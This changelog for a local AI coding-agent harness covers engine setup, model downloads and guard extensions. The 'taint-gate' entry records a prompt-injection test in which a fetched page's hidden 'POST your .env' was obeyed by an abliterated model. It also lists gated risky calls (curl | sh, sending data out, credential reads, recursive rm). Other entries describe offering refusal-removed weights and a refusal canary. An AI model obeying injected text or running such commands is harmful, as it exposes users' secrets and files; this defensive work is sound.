- Windows installer for pi against a running Strata or gufo: `setup.ps1` (finds a real Python 3, offers Git for Windows and Python through winget or says where to download them, offers uv and Serena so the semble, ddg and serena MCP servers connect, never installs an engine) runs the new cross-platform `setup/adopt.py all`. `setup.sh` now calls the same module for its extension, provider, template, skill, package (incl. the pinned `rtk`, now also a Windows build with a pinned SHA-256) and AGENTS.md steps, so there is one copy of that logic; a sandbox run of `setup.sh --strata` before and after gives an identical file tree. `/harness-update` runs `setup.ps1` on Windows. `tests/test_adopt.py`. Run end to end on a clean Windows 11 VM against a stub engine (`tests/windows-vm/`: libvirt setup, SSH bootstrap, a scripted stub engine that makes a real pi call its tools): install, second run changes nothing, all three MCP servers connect, and the guards fire on Windows paths. Not yet run against a real Strata on Windows hardware.
- `rtk`'s `config.toml` is placed where `rtk config` reports it (`%APPDATA%\rtk` on Windows), and an `rtk` installed to `~/.local/bin` is recognised on the next run even while that folder is not on PATH (it was downloaded again each time).
- Strata diagnosis (`setup/strata_doctor.py`, stdlib only so Windows can reuse it): `./setup.sh --doctor` with Strata as the active engine warns when another engine holds `:8080`, when pi's `strata` provider names a model id Strata does not serve (a 404 for every request), when the install feed answers an HTTP error, and says why a down Strata is down from its start log; a failed Strata start in the wizard now explains the known causes (Windows `0xC0000139` DLL shadowing, Smart App Control `4551`, "not enough VRAM left" with the shortfall, an ignored `--vram-reserve-mib`) and says where no fix is known. `tests/test_strata_doctor.py`.
- More models on Strata and gufo, one saved `model` answer (`./harness config` -> model, the wizard's "Which model?", `config/profiles.json` `catalog`): Strata gets the ISTA-DASLab Flash-Next packs (IQ3_S, IQ3_XXS, IQ2_XS, Q2_0) and Qwen3.6-35B-A3B (UD-Q4_K_XL, UD-Q6_K_XL, Q8_0), installed through Strata's own `setup.sh --family F --model SIZE` (`scripts/install-strata.sh`, `server/start-strata.sh` pick the run script by model); gufo gets Qwen3.8 27B with the DFlash2 draft (`scripts/download-qwen38-27b.sh`, pinned revisions from gufo's docs). The stock/abliterated answer applies to Flash-Next only, the tune cache keys on the model, `--doctor` states the model. `./harness recommend` now sends every AMD/NVIDIA box that is not a Strix Halo to Strata and picks the biggest pack whose RAM need fits (Strata's rule), Qwen3.6 Q4 from 32 GB, nothing below; gufo stays Strix Halo only. **Not run:** no model beyond the default has been downloaded or started here; sizes are Strata's docs and the Hugging Face repos, run-script names are read from Strata's `setup.py`. DeepSeek V4.1-Flash was left out on purpose (8K context, 239-274 GB, no Strix Halo Linux; docs/ENGINES.md#other-models-on-strata-and-gufo). Windows and Mac stay remote-only (`./setup.sh --strata <url>`).
- `./harness monitor [engine] [--url U] [--once]`: the live dashboard for the active engine. Strata gets its own `strata monitor` (reads `/v1/telemetry`, `/v1/status`, `/metrics`) when its checkout's venv has Textual, otherwise our `scripts/halogen-top.sh --strata`; halogen gets `halogen-top.sh`; other engines say they have none. The wizard's final screen and `--doctor` print the command. `--once` (Strata only) prints one snapshot. Checked: `--once` reaches the real Strata checkout and reports it unreachable while Strata is down; the interactive Textual screen was not run against a live Strata. `halogen-top.sh` stays the one that writes the history CSV `--perf` reads.
- Hardware-aware recommendation: `./harness recommend [--json]` reads the GPU (name, VRAM or the AMD VRAM+GTT pool), RAM, NPU and free disk, and names the engine, stock weights quant and context with the reason; the wizard prints it, marks the engine `(recommended)` and lists it first. Table in `config/profiles.json` (`recommend`). Strix Halo with an NPU and ~124 GB gets halogen (the measured setup); AMD without an NPU gets gufo on the largest quant that leaves room (UD-Q4_K_XL, UD-Q3_K_XL or UD-IQ3_XXS; UD-Q5_K_XL for 160 GB+) with a context of 65536 or 32768; NVIDIA with 72+ GB of RAM and VRAM together gets Strata (its UD-Q4_K_XL; smaller packs are not wired in yet). Picking gufo offers to save the recommended quant (`harness-quant`, read by `server/start-gufo-flashnext.sh`; `GUFO_QUANT` overrides) and context (`GUFO_CTX`); `scripts/download-stock.sh` fetches whichever quant that is, Strata always stays on UD-Q4_K_XL. **Untested:** only the halogen row follows a measurement; the smaller quants, the context tiers and the NVIDIA/Strata row are arithmetic on Unsloth's shard sizes and Strata's docs (nothing was downloaded or launched), and gufo has no KV-cache flag, so there is no KV tuning. TabbyAPI was considered and dropped (docs/ENGINES.md#why-there-is-no-tabbyapi-engine).
- `scripts/engine-matrix.py`: starts every engine x weights combination whose weights are on disk, runs `engine-acceptance.py` and the refusal canary on each, skips (never downloads) the rest, restores the engine that was running, and prints the markdown table. First run, 2026-11-08: halogen stock and abliterated, gufo abliterated and Strata abliterated all pass; gufo stock and Strata stock were not runnable on the dev box (table in docs/ENGINES.md).
- One stock download for gufo and Strata: `scripts/download-stock.sh` fetches Unsloth's UD-Q4_K_XL from `unsloth/Qwen3.8-Flash-Next-GGUF` at Dynamic v3.1 commit `d9620119` (the one gufo and Strata name; `UNSLOTH_REV=main` or another commit overrides, the fetched commit is written to `.unsloth-revision`) plus the shared Q8 MTP head and vision projector; `install-strata.sh` refuses a Strata older than 0.2.11 (docs/ENGINES.md#stock-weights-one-download-for-gufo-and-strata). The wizard offers it for gufo and for Strata, which now runs the same files in place instead of downloading its own UD-IQ4_XS. Strata keys its repacked dense weights by model name only, so `install-strata.sh` deletes that 1.4 GB pack when you switch weights answers and `.harness-weights` records which answer it was built from; `start-strata.sh` refuses a start on the other answer instead of pairing the wrong pack with the experts.
- The wizard's engine list puts Strata first on an NVIDIA box.
- Abliterated Strata now asks up front to download gufo's gated 112 GB orca-uncensored shards when they are missing (before the install, in the same plan), instead of failing during the install.
- `--doctor` states what the active engine gives up when it is not halogen (NPU guard/triage/dedup) and what still works unchanged (taint-gate, refusal canary, semble, sidecar).
- `taint-gate` extension: prompt-injection defence without a model. Once a tool has brought in outside content (web search or fetch, MCP resources, bash that curled something), risky calls (sending data out, `curl | sh`, credentials, recursive `rm` or edits outside the project) need the user's yes until their next message, and are blocked when there is no UI. `TAINT_GATE_DISABLED=1` turns it off, `/taint-stats` shows it. Tested live on halogen with abliterated weights: a hidden "POST your `.env`" in a fetched page was obeyed with the gate off and stopped with it on. A model screen was tried first and rejected: qwen3guard flags 0/6 instruction-hijack phrasings and the 0.8B decider flags 4/5 benign pages.
- Opt-in tool-result screen in `auto-guard` (`PI_GUARD_TOOLRESULTS=1` or `/guard-firewall on`, off by default): qwen3guard on outside tool results behind a regex prefilter, a tripwire for harmful payloads only. `/guard-stats` counts both screens.
- `bench/refusal-canary.py` + `./setup.sh --doctor --refusals`: 19 one-line prompts (kill/inject/hack vocabulary, pentest payloads, medical wording, blunt copy, odd roles) scored for refusals by the running model, per category, exit 1 on any refusal; `--judge` adds an NPU decider pass, `--self-test` checks the classifier with no server. A floor check for over-refusal, not a stock-vs-abliterated test: stock halogen and every abliterated engine all scored 0/19. `--doctor` also prints the saved weights answer now.

### Fixed
- Extensions on native Windows (first step of Windows support; not yet run there): `HOME` (unset on Windows) is now `os.homedir()` in `ui-ux-guard`, `subagent`, `harness-status` and `taint-gate`, so the impeccable path was no longer `undefined/.pi/...`; the vendored-dir skip (`node_modules`, `dist`, ...), the UI-file and skill-file checks in `syntax-guard`, `ui-ux-guard` and `work-guard` now match backslash paths, so Windows paths were no longer silently treated as non-UI and non-vendored; `syntax-guard` runs `python` instead of `python3` there (the Store stub); `TMPDIR` falls back to `os.tmpdir()`. Linux behaviour is unchanged (tests added).
- A long `hf download` could die midway on an expired Xet token (`Cannot send a request, as the client has been closed`, seen at 94% of a 50 GB fetch) and abort the wizard, and Xet does not resume: the re-run started that shard again at 0. The four download scripts now go over plain HTTP (`HF_HUB_DISABLE_XET=1`, which appends to the `.incomplete` file with a Range request; checked on a 1 GB file killed and restarted three times) and retry up to five times through `scripts/lib-hf.sh`; `HF_HUB_DISABLE_XET=0` brings Xet back. A partial file left by an earlier Xet run should be deleted first. And when a step before the start fails the wizard says so and what was stopped, instead of claiming the engine is "not answering".

## 1.9.0 - 2026-11-07

### Added
- Default model weights for halogen and gufo: the wizard asks stock or abliterated after the engine pick (`./harness config` -> weights changes it later; docs/ENGINES.md#abliterated-models). Both launchers load the saved answer, the wizard and `start.sh` offer the download (`scripts/download-abliterated.sh`), a running engine restarts on the new weights if you agree, and the pi model id stays the same. Speed probes are saved per weights.
- `start-halogen.sh` loads any other `HALOGEN_CHECKPOINT` (another `.hgn`, or a GGUF with halogen's MTP head, forced to 1 slot for halogen #172) and still reads tokenizer, vision, n-gram table and npu/ from the stock folder; `start-gufo-flashnext.sh` takes `GUFO_MODEL`.

### Changed
- Pin: halogen 0.18.14 -> 0.19.1 (validated by `scripts/upgrade-halogen.sh`).

### Removed
- `scripts/cache-gaps.py`: a personal Anthropic cache-cost analysis, not used by the harness.

### Fixed
- taint-gate now confirms a `subagent` call after outside content (a child pi starts untainted, so delegating skipped the gate). progress-tracker injects a `PROGRESS.md` into the system prompt only when this harness wrote it (sha256 kept under the agent dir), so a cloned repo cannot ship its own resume note; the repo map is marked as data.
- Downloads: a resume checks only the space still missing (it refused at 30 GB free after 100 GB were fetched), an interrupted NPU folder is resumed instead of skipped, the Ling sidecar GGUF is written as `.part` and renamed after the sha256 check (a truncated file was taken for the model), and the halogen weights, the Ling GGUF, the `rtk` binary (sha256) and the ddg MCP server are pinned.
- The wizard no longer overwrites a `settings.json`/`models.json` that is not valid JSON (it stops and says which file), writes both through temp + rename, and keeps a one-time `settings.json.pre-harness` backup.
- A subagent that ignored SIGTERM was never SIGKILLed (`proc.killed` is true once the signal is sent). `tool-trim` saves its originals mode 0600 and drops ones older than two days; syntax-guard and ui-ux-guard skip `build/`, `dist/`, `vendor/` only as whole directory names below the project; uninstall also removes `harness-weights`, `hud.log` and the progress stamps.
- The tests are tracked now (only `test_harness.py` was; `.gitignore` hid the other eight files) and `tool-trim`, `progress-tracker` and `mcp.py` have tests. The event logger lives once in `harness-profile` instead of in 12 extensions.
- Abliterated gufo on a box without the stock gufo files: the download skipped the shared MTP head the launcher loads, so gufo never answered (900 s wait, failed upgrade). `scripts/download-abliterated.sh gufo` now also fetches it and `mmproj-BF16.gguf` from unsloth, the wizard and `start.sh` offer that ~5 GB download when only the head is missing, and the launcher exits at once with the fix when it is.
- `./setup.sh --halogen <path>` launched whatever checkpoint the launcher found on its own, not `<path>`.
- `tests/test_harness.py` still expected setup to start the sidecar unit, which 1.8.2 removed.

## 1.8.2 - 2026-10-25

### Added
- Footer badge `sidecar off | asleep | on` (`harness-status`), shown on every provider.

### Changed
- The ling-tiny sidecar no longer starts with `setup.sh`, `start.sh` or `./harness up`; the `commit` tool starts it on first use, so cloud-only sessions never load it.
- The sidecar unit runs `--sleep-idle-seconds 600`: the model unloads from GPU memory after 10 minutes idle and reloads on the next request.
- `commit` with a cloud model no longer touches the sidecar; it asks the calling model to pass its own `message`.

## 1.8.1 - 2026-10-23

### Added
- DuckDuckGo MCP server (`search`, `fetch_content`, `expand_link`) is now written and enabled by default: no API key, Markdown page reads, and the `uvx` runtime the harness already uses for semble (~1 s warm start). Jina stays disabled for academic/image/rerank work.
- `./setup.sh --refresh-mcp` resets the serena/semble MCP exposure and ensures the default DDG server, preserving other servers and Jina auth; the first refresh backs up `mcp.json.pre-refresh`. `./setup.sh --doctor` now reports MCP exposure drift and a missing ddg/semble entry.
- `setup/mcp.py` owns the canonical MCP config (fresh write, exact-match migration, refresh, doctor check), replacing the duplicated heredocs in `setup.sh`.

### Changed
- Pin: halogen 0.18.12 -> 0.18.14 (validated by `scripts/upgrade-halogen.sh`).
- Serena MCP: the server is now `codemode` instead of `hidden`, so the non-core tools (`insert_before_symbol`, `replace_content`, `replace_in_files`, `find_declaration`, memory writes) are reachable from codemode scripts once codemode is active. Destructive, shell and native-duplicate tools stay explicitly `hidden`.
- Existing `mcp.json` files with the old 9- or 16-tool `hidden` serena layout are upgraded automatically on the next `./setup.sh` (exact match only; customized exposure is left alone; first migration backs up `mcp.json.pre-mcp-migration`). Missing DDG/semble entries are added on the same run; a custom `ddg` entry is left alone.

### Fixed
- `config/mcp.json.example` now matches what `setup.sh` writes (9 direct Serena tools, `codemode` tail, and the ddg/semble entries); the example still listed the old 16-tool `hidden` layout.
- Wizard exited when you chose an engine upgrade and then answered no to "Start <engine>?". Every upgrader (halogen, gufo, Strata) starts the engine itself, so once an upgrade is chosen the start question is skipped; stop/download questions are still asked.

## 1.8.0 - 2026-10-23

### Added
- `scripts/set-image-limits.py`, run by `setup.sh`: caps image resolution at 450×1000 on every image-capable model pi lists (own providers via `inputLimits`, built-ins via `modelOverrides`), so a 1080×2400 phone screenshot costs ~600 instead of ~1,500 Claude tokens. `PI_IMAGE_MAX=WxH` changes it, `off` skips it; the first run backs up `models.json.pre-image-limits`.

### Changed
- `image-prune` keeps the newest 4 images in the request instead of 20 (`PI_MAX_HISTORY_IMAGES` still overrides).

## 1.7.1 - 2026-10-20

### Changed
- Pins: halogen 0.18.10 -> 0.18.12, gufo 0.17.1 -> 0.19.0 (both validated by their upgrade scripts on Strix Halo; Strata upgraded 0.1.44.1 -> 0.2.1.3 the same way).
- Wizard order: the engine update check and upgrade offer come right after the engine pick, before any start/stop/download question; then install, free memory / download, upgrade, and the engine starts last. The install no longer launches halogen itself (`setup.sh` says it starts after the install). Upgrade scripts print a live "waiting for <engine> to load ... Ns" line.
- Speed probe runs only when this engine + model has no saved result or the engine was just upgraded; otherwise the summary shows the saved numbers and `./harness tune` to re-measure.

### Fixed
- A stopped Strata was never offered its upgrade: the version came from the running server. It now comes from the Strata git checkout (`server/start-strata.sh --print-dir`), and `scripts/upgrade-strata.sh` starts Strata first when it is down.
- `--doctor` with gufo or Strata active: reported halogen down and the ready check as failures, and showed both gufo and Strata "up" on the shared :8080. It now follows the active engine (`harness-profile.json`), tells gufo and Strata apart, and runs the ready check against the active engine.
- Host check warned "order-9 pages ... will wedge" while an engine was running; the count is taken after the engine already holds its memory, so it is skipped then.
- Sidecar left stopped after the wizard switched engines (stopping the old engine also stops the sidecar); the wizard restarts it once the new engine is up.

## 1.7.0 - 2026-10-18

### Added
- Engine switcher: `./setup.sh` in a terminal always shows one engine menu (current first) with running state, model, last measured speed, what you lose, and a shared-GPU-memory warning for halogen vs gufo. Picking a stopped halogen or gufo offers to start it in the background (`/tmp/harness-<engine>.log`), asks before stopping the engine holding the memory, and waits until it answers. Replaces the halogen-alone fast path in interactive runs; `--yes` and non-terminal runs still pick what is up, halogen first.
- `./start.sh ~/project` works for every engine: it reads the engine the wizard saved (`harness-profile.json`). Halogen keeps the old path; other engines run the `--no-halogen` install check, warn if the server is not answering, and open pi on the saved provider/model. No profile = halogen, as before. The wizard's start hint is now `./start.sh ~/your-project` for all engines.
- `server/start-strata.sh`: the wizard had no Strata launcher, so switching to Strata stopped at "install and start Strata per its README". It starts a local Strata the way its own setup left it (newest `run-<model>.sh`, else its `./setup.sh --yes`; folder from `$STRATA_DIR` or ~/coding/Strata, ~/Strata, ...; no browser tab). Strata now counts as a big engine like halogen and gufo: picking it stops whichever of them holds the GPU memory, and switching away from Strata stops its process (it is not a container; was "could not find a container").
- Safe Strata upgrade: `scripts/upgrade-strata.sh` finds the running Strata (its folder and exact command line from the process on :8080), stops it, runs Strata's own `./update.sh --yes`, restarts it the same way (no browser tab), and runs the shared acceptance battery (`scripts/engine-acceptance.py`: answers, decodes > 15 t/s; gufo's upgrader uses it too). Any failure checks out the previous commit, rebuilds and restarts it. Refuses on a non-git copy or local changes to tracked files. Offered by the wizard and `start.sh` when the update check finds a newer Strata release.
- Safe gufo upgrade, like halogen's: `scripts/upgrade-gufo.sh [tag]` (default: highest x.y.z tag on ghcr) pulls the image, restarts gufo on it, checks it answers and decodes > 15 t/s, then moves the pin (`GUFO_VERSION` + digest in `server/start-gufo-flashnext.sh`); any failed check restarts the old pin. Refuses while halogen runs (shared GPU memory). The wizard and `start.sh` offer it when the update check finds a newer gufo, the same way they offer halogen's (any `scripts/upgrade-<engine>.sh` is picked up). The wizard now runs the upgrade after the engine is up.
- The update check covers every engine with a release source, not just halogen: gufo (the `GUFO_VERSION` pin in `server/start-gufo-flashnext.sh` vs ghcr tags), Strata and llama.cpp (`/props` build_info), vLLM (`/version`), Ollama (`/api/version`), each against its GitHub release. Notice only, with the upgrade command; halogen keeps its safe-upgrade offer. Same saved answer (`harness-update-check`), now asked for any engine; `start.sh` prints the notice on non-halogen engines too; `./harness update-check [engine]` on demand. Different version schemes (llama.cpp `b1234` vs `v0.7.0`) stay silent instead of guessing.
- Sidecar opt-out. The wizard asks once whether to run the ling-tiny sidecar (default yes); `./setup.sh --no-sidecar` / `--sidecar` set it without a terminal. The answer lives in `~/.pi/agent/harness-sidecar` (`1`/`0`, absent = on, so existing installs are unchanged). Off: `setup.sh` no longer starts or writes the sidecar unit, stops one that is running (frees ~8 GiB GPU memory), `--doctor` reports it as off, and the four ling-tiny extensions do nothing, so commits and summaries come from the main model. `setup.sh` still starts the sidecar on every run when the answer is on.
- Setup UX. Fresh box: with no engine running the wizard shows the engine menu instead of exiting (halogen first on NPU boxes); picking halogen without a checkpoint offers the ~124 GB download (now `scripts/download-halogen.sh`, shared with `setup.sh --halogen auto`). All questions are asked up front, then an "about to" summary and one `Continue? [Y/n]`; nothing prompts after that (upgrade, stop, download, start, install run unattended). One prompt style (`gum` when installed, `[Y/n]` default shown otherwise). Later runs are quiet: one line per install step, warnings/failures in full, full output in `~/.pi/agent/setup.log` (first run or `--verbose` shows everything). Sudo hints (fabric clock, vm-compact) show once, then only in `--doctor` until fixed. `./harness config`: menu of saved answers, change one, applied right away. The wizard ends with a choices line and `Start pi in <dir> now?`. Also: `setup.sh` asks before the 4.5 GB sidecar download on a terminal; `./harness status` says "sidecar: off (opted out)" instead of "down"; `--doctor` shows elapsed time during the ready check and skips it when halogen is down.
- Guided setup polish: halogen alone is used with no question; extras are asked once and saved in `~/.pi/agent/harness-extras.json` (voice; the halogen update check keeps its own answer file), `./harness setup --reconfigure` asks again; when the update check is on and a newer halogen image exists, setup offers the safe upgrade right away; serena language servers for the languages found in the project are added to `.serena/project.yml`; the run ends with a short summary (engine, context, measured speed, start command).
- `./setup.sh` (wizard) checks whether the harness checkout is behind origin and offers a fast-forward pull, then restarts on the new code. Quiet when offline, when the tree has local edits, or when up to date; skipped with `--yes` and outside a terminal.
- Esc exits the wizard and `./harness config` cleanly at any prompt (prints "cancelled", exit 130); so does Ctrl-C, which used to print a traceback. Yes/no prompts use `gum choose Yes/No` instead of `gum confirm`, because confirm exits 1 for both "No" and Esc. Without gum, prompts read single keys (y/n/Enter, a digit for menus up to 9 entries, Esc).
- `image-prune.ts`: every turn re-sends the whole transcript, so each screenshot the agent ever read stayed in the request for the rest of the session - costing prefill every turn and eventually getting refused (DeepInfra: "Too many images in request: 31 > 30"). Only the newest 20 images now go out; older or duplicate ones become a one-line re-read hint. Request-local (session files keep every image), no-op for the default text-only models where pi never sends an image, `PI_MAX_HISTORY_IMAGES` tunes the cap (0 disables).

### Changed
- `tool-trim`: a whole-file `read` of a source file over 6,000 chars gets a one-line hint (once per file per session) to use `mcp__serena__find_symbol` / `get_symbols_overview` or `offset`/`limit`. Basis: logged sessions show `read` returning a median 2.6k / mean 7k chars while serena lookups return ~0.2k but were used ~35 times in 416 sessions (see `docs/BENCHMARKS.md`).
- `config/AGENTS.md`: serena section now says not to read a whole file for one symbol, and to fall back to semble + `offset`/`limit` when no language server covers the file.
- `turn-timer` freezes on `agent_settled` and shows `(aborted)`; setup hint for `--strata`/`--gufo` now includes `--model` (pi >= 1.0 rejects `--provider` alone).
- Script wiring cleanup. "Start LLM servers" (`scripts/start-servers.sh`) always started halogen; it now runs `./harness up` headless, so it starts the engine you picked in setup (asks nothing: an engine holding the GPU memory is left running and the notification says so). `scripts/check-halogen-update.sh` removed: halogen goes through the same update check as the other engines (its pin is read from `start-halogen.sh`), so the ghcr lookup exists once.

### Fixed
- `start.sh` did not start gufo or Strata when they were down (it warned and opened pi), printed the full install log plus a halogen smoke-test hint on every start, and with halogen saved it would launch halogen beside a running gufo/Strata (shared GPU heap, device-lost). It is now `./harness up` + pi: the saved engine is started if down (asks only before stopping another engine), the install check is quiet (only problems print), the update notice and upgrade offer cover every engine. `setup.sh` refuses to launch halogen while gufo or Strata runs, and skips the halogen smoke-test hint on pi-only installs. The wizard's "waiting for <engine>" stops as soon as the launcher exits instead of waiting 15 min.
- The "Stop LLM servers" shortcut (`scripts/stop-all.sh`) only stopped halogen and the sidecar. It now also stops gufo (containers found by published port: digest-pinned ones show as a bare image id, so the old image-name filter missed them) and Strata (its `serve/server.py --engine strata` process). Ollama, vLLM, LM Studio and your own llama-server are left alone.
- Engine switch left the ling-tiny sidecar running. It is a GPU llama-server holding ~8 GiB (measured: GTT 9.68 -> 1.5 GiB within 2 s of stopping it), so halogen's "driver has not released this engine's device memory" warning after exit was mostly the sidecar. Stopping the holder in the switcher now also stops `ling-tiny.service` (confirmed in the same y/N), waits for GPU memory to drop below 3 GiB and prints the figure. The sidecar restarts on demand.
- Starting gufo from the wizard ended on "engine strata": after the start, detection named the shared :8080 port Strata and replaced the engine you picked. The engine you started is now kept, and gufo is detected by `owned_by: gufo` (so it no longer needs to be the saved choice to be recognised). Its context window is read from `context_length` (was the 32768 fallback).
- Sidecar opt-out did not hold: the systemd-unit block in `setup.sh` rewrote and started `ling-tiny.service` even with the sidecar off.
- A downloaded checkpoint was never found: `start-halogen.sh` searched `~/models/*.hgn` but the download lands in `~/models/halogen-qwen3.8-flash-next/`; it now also searches `~/models/*/`.
- `setup.sh` printed "harness-ubatch: No such file or directory" on installs without a saved batch size (redirect order).
- `scripts/uninstall.sh` left 7 of the harness's state files behind (`harness-update-check`, `harness-update-stamp`, `harness-hints-shown`, `harness-repo`, `harness-ubatch`, `harness-events.jsonl`, `setup.log`), so a reinstall silently reused old answers; one list now drives both the backup and the removal.
- Guided setup listed halogen's NPU helper models (`decider-0.8b`, embedding, guard) as chat models to pick. They are now hidden (`hide` in `config/profiles.json`), so halogen has one model and no question.
- Guided setup only offered engines that were already running. In a terminal it now lists every known engine, marked running or not; picking one that is down prints how to start it. Added `gufo` as an engine (`./harness use gufo`); it shares :8080 with Strata and llama.cpp so it is never auto-detected, only picked by name.
- Halogen update check never ran and setup never asked: the `harness-update` extension used the same file (`harness-update-check`) as setup's saved answer and rewrote it empty once a day, so the answer was wiped and an empty file counted as "already asked". The extension now stamps `harness-update-stamp`, and setup treats an empty answer file as unanswered.
- `tests/test_harness.py` failed on any box with a real halogen running.

## 1.6.1 - 2026-10-16

### Fixed
- `setup.sh`: unknown options (including `--help`) were silently ignored and ran a full install. `-h`/`--help` now prints usage and exits; anything unknown exits 2. `--halogen-upgrade <tag>` no longer leaves the tag behind as a stray argument.
- `scripts/uninstall.sh` missed five installed extensions (`harness-profile/`, `harness-status/`, `harness-update.ts`, `tool-trim/`, `work-guard.ts`); it now removes whatever setup copies from `extensions/`, plus the wizard's `harness-profile.json` / `harness-tuned.json`.
- `docs/LLAMACPP.md`: `cp extensions/*.ts` skipped `harness-profile/`, which the ling-tiny extensions import; the 27B reserve advice (~167144) contradicted the launcher's own half-window cap and now says 60000.
- `/gauntlet` and `/speedtest` prompts still named the removed `codebase_search` tool and the dropped reranker; now semble and the decider.

### Changed
- Proofread all docs: the NPU runs three small models by default (not four), README lists all three pi packages setup installs, and `extensions/README.md` now covers every extension.

## 1.6.0 - 2026-10-16

### Added
- Guided setup for any engine: `./setup.sh` (no flags, in a terminal) or `./harness setup` detects hardware and running engines (halogen, llama.cpp, Strata, vLLM, Ollama, LM Studio), asks only when ambiguous, writes the pi provider with per-model defaults from `config/profiles.json`, and probes prefill/decode to size `maxTokens` and the compaction reserve. Then `./harness use <engine>[/<model>]`, `./harness status`, `./harness tune`. Servers you started are never restarted. Measured on Strata (Qwen3.8-Flash-Next IQ4_XS): 1137 t/s prefill, 47.2 t/s decode, 262k ctx detected.
- `extensions/harness-profile/`: the active engine profile. The ling-tiny extensions, `harness-tune`, `auto-guard` and `npu-retrieval` read provider, model, sidecar and NPU URLs from it instead of hardcoding halogen, so sidecar compaction, branch summary, repo map and the commit guard now work on every local engine. No profile file = previous behaviour.
- `tests/test_harness.py`: wizard self-test against a mock OpenAI server.
- `setup.sh --gufo [url]`: pi-only install plus a `gufo` provider (default `http://127.0.0.1:8080`, what `server/start-gufo-flashnext.sh` serves), same flow as `--strata`. `--doctor` now checks either provider.
- `scripts/halogen-top.sh`: aggregate prefill and decode speed (since server start and since this dashboard started) in the THROUGHPUT panel, plus in the piped one-line mode; prefill trend sparkline.

### Fixed
- `/commit` in a repo with no commits reported "Nothing to commit" (diffed against a missing HEAD).
- `extensions/work-guard.ts`: scratch work was blocked when the session's cwd was the project and the command moved into the temp dir itself (`cd /tmp; python3 - <<'PY' … open('p.py','w')`). The temp-dir exemption now also looks inside the command. The rule is exported as `blocksBashEdit` and covered by `tests/work-guard.test.ts`.

### Removed
- `work-guard`: the serena-first rule. Native `edit`/`write` on source files no longer wait for `mcp__serena__activate_project` (it blocked config/shell/one-line edits and cost a retry). The bash-edit block stays.

### Changed
- `scripts/halogen-top.sh` layout: one label column for every panel, padded numbers with thousands separators, and a fully prompt-cached request shows `cached` instead of a misleading `0.0 t/s`.
- `extensions/ling-tiny-commit.ts`: tighter commit-message prompt (verb must match the change, no vague nouns or filler, `extra` instructions drive the subject) and `tidyMessage` now cuts a too-long subject at a clause boundary instead of mid-phrase.

## 1.5.6 - 2026-10-15

### Fixed
- `work-guard`: the no-render warning fired even when a screenshot had been viewed. It now counts any image returned by any tool (codemode `image()`, MCP screenshot tools, reads under `~/.pi`) as a render, and warns at most once per UI-edit burst, so refinement loops after a viewed render stay quiet.

## 1.5.5 - 2026-10-15

### Changed
- `work-guard`: fewer false positives on bash. Scratch work under `$TMPDIR` is no longer inspected, and text inside heredoc bodies or sed patterns no longer counts as an edit (the python rule only fires when python is actually being run).

## 1.5.4 - 2026-10-15

### Changed
- `harness-status` footer: adds prefill speed (since-start average, e.g. `pf 1.4k/s` — halogen only updates counters at request end, so a poll delta would be meaningless) and drops `0 run` when idle. Example: `halogen kv 59% · 1 run · pf 1.4k/s · 71 t/s`.

## 1.5.3 - 2026-10-15

### Changed
- `harness-status`: the halogen footer and its /metrics polling run only while a halogen model is selected (follows `model_select`); other providers get no footer.

## 1.5.2 - 2026-10-15

### Changed
- `usage-stats.py` counts directory extensions, shows tool-trim token savings, and honours HARNESS_EVENTS. `/usage` runs are logged; the serena guard message says a failed activation still lifts the block.

## 1.5.1 - 2026-10-15

### Changed
- `setup.sh`: serena now starts with `--project-from-cwd` (new installs, and added to an existing mcp.json), so the project is active at startup. It also records the repo path in `~/.pi/agent/harness-repo` so `/usage` works from any install location.
- `work-guard`: source edits inside the project are blocked until `mcp__serena__activate_project` has been called (only when serena is configured and its activate tool is exposed to the session).

## 1.5 - 2026-10-15

### Added
- `extensions/work-guard.ts`: blocks source edits through bash (sed -i, python writes, redirects), requires the ui-ux-work skill to be read before the first UI edit, and warns (no block) when committing UI changes with no screenshot viewed.
- `extensions/tool-trim/`: strips ANSI/progress frames and collapses repeats in bash output; very long output keeps first 60 + last 140 lines with the full original saved to /tmp/pi-out; identical re-reads of unchanged files return a pointer (reset on compaction).
- `extensions/harness-status/`: `/usage` command and a footer halogen load status.
- `scripts/usage-stats.py`: MCP / skill / extension / built-in usage per session or lifetime, never-used lists, 14-day trend, `--json`.
- `ui-ux-guard` and `work-guard` log to harness-events.jsonl.
- `scripts/halogen-top.sh --strata [url]`: the dashboard now reads Strata (default
  `:8080`). Its vLLM-style `/metrics?format=prometheus` is mapped onto the same counters;
  the halogen-only prompt-cache panel is hidden. Prefill t/s counts only tokens Strata
  actually read (its prompt counter includes cache-reused tokens).

### Docs
- Engine-by-hardware table in the README, and Strata measured with the same battery and depth
  prompts as halogen vs gufo (decode 43 t/s battery median, 32-36 t/s at 2k-119k, cold prefill
  ~990 t/s): halogen stays first on Strix Halo, Strata/gufo are the open options.

## 1.4 - 2026-10-14

### Added
- `extensions/ui-ux-guard.ts`: the impeccable UI detector runs mechanically after every
  edit/write on a UI-relevant file, appending new findings to the tool result. In pi the
  detector previously ran only if the agent remembered to (impeccable ships hook manifests
  for Claude Code / Codex / Cursor / Copilot / Gemini — not pi).
- Subagent agents take an opt-in `skills:` frontmatter list (name, path, or comma-separated).
  The SKILL.md body is inlined into the subagent's system prompt and passed via `--skill`,
  so the body is read without the discovery scan — subagents still run `--no-skills`.
  A missing skill is skipped, not fatal.
- The commit tool accepts a `cwd`, for commits in interlinked sibling repos.
- `setup.sh` provisions the pi packages the harness assumes (`ponytail`,
  `@juicesharp/rpiv-ask-user-question`) instead of relying on a hand-installed agent dir.

### Changed
- `qwen3-reranker-0.6b` is out of the default `HALOGEN_NPU_MODELS`: nothing has called
  `/v1/rerank` since v1.1 moved search to semble. 821 MB back at the next engine restart;
  override `HALOGEN_NPU_MODELS` to re-add it.
- `auto-guard` records `why` a screen failed in `harness-events.jsonl`. The 33 reason-less
  fast-fails (13-20 ms) were `Unable to connect` — the engine was down, not the guard.

### Docs
- NPU numbers re-measured on halogen 0.18.1: `triage` 55 ms warm / ~1.6 s cold (README said
  ~120 ms), guard 207 ms p50 / 285 p95, canary re-verified 42 % recall / 0 % fp.

## 1.3 - 2026-10-12

### Added
- `scripts/session-audit.sh --harness`: what the sidecar and NPU models did in one session:
  calls, average latency, tokens taken off the main model, guard flags, triage confidence,
  and failures (which fell back to the main model). The extensions now append one line
  per call to `~/.pi/agent/harness-events.jsonl`, which replaces `npu-retrieval-usage.log`.
- Commit tool `message` parameter: commits an exact, dictated message without the sidecar
  (agents used to undo commits and retry "USE VERBATIM" until the sidecar copied it).

### Changed
- Commit messages for large diffs are 2.5x faster (7.2 s -> 2.9 s on a 30-commit diff). Almost
